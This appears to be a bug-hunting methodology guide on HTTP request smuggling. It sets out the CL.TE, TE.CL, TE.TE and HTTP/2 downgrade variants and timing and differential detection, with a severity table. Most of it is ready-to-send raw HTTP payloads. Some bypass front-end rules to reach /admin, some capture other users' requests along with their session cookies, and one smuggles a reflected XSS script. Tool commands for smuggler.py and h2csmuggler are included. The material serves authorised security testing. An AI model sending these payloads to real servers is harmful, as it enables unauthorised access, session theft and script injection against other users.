# Hunt: HTTP Request Smuggling

## Overview

HTTP request smuggling occurs when a front-end (load balancer/CDN) and back-end server disagree on where one HTTP request ends and the next begins, due to ambiguous `Content-Length` and `Transfer-Encoding` headers.

## Variants

### CL.TE (Front-end uses Content-Length, back-end uses Transfer-Encoding)

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length)

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```

### TE.TE (Both understand TE, one can be confused)

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: x-obfuscated

5c
SMUGGLED
0


```

## Detection

### Time-Based Detection

**CL.TE Test** (should hang for a few seconds if vulnerable):
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
Z
Q
```

**TE.CL Test** (should respond immediately vs hang):
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

### Response-Based Detection (Differential)

Send two requests back-to-back:

**Request 1 (poison):**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404doesnotexist HTTP/1.1
X-Ignore: X
```

**Request 2 (normal):**
```http
GET / HTTP/1.1
Host: target.com
```

If Request 2 receives a 404 response → smuggling is working.

## Exploitation: Bypass Front-End Controls

```http
# Smuggle a request to an endpoint blocked by front-end rules
POST / HTTP/1.1
Host: target.com
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

## Exploitation: Steal Other Users' Requests

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 197
Transfer-Encoding: chunked

0

POST /save-comment HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 400

comment=
```

The next victim's request gets appended to the `comment=` parameter, exposing their session tokens, cookies, etc.

## Exploitation: Session Fixation via Reflected XSS

```http
# Smuggle a response that sets an attacker-controlled cookie
POST / HTTP/1.1
Host: target.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /xss-reflected?param="><script>alert(1)</script> HTTP/1.1
X-Fake-Header: X
```

## Tools

```bash
# Burp Suite Professional — HTTP Request Smuggler extension
# (Scan → Active scan for request smuggling)

# smuggler.py (community tool)
python3 smuggler.py -u https://target.com -v

# h2csmuggler (HTTP/2 to HTTP/1.1 downgrade)
python3 h2csmuggler.py -x https://target.com https://target.com/admin
```

## H2.CL / H2.TE (HTTP/2 Downgrade Smuggling)

Front-end speaks HTTP/2, back-end speaks HTTP/1.1:
```
:method POST
:path /
:authority target.com
content-type application/x-www-form-urlencoded
content-length 0

GET /admin HTTP/1.1
Host: target.com
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Front-end bypass to access admin/internal | High-Critical |
| Stealing other users' session tokens/cookies | Critical |
| Cache poisoning via smuggling (affects many users) | Critical |
| XSS delivery via response splitting | High |
| Account takeover via stolen credentials | Critical |
| Confirmed smuggling (time-based, no concrete exploit) | Medium-High |
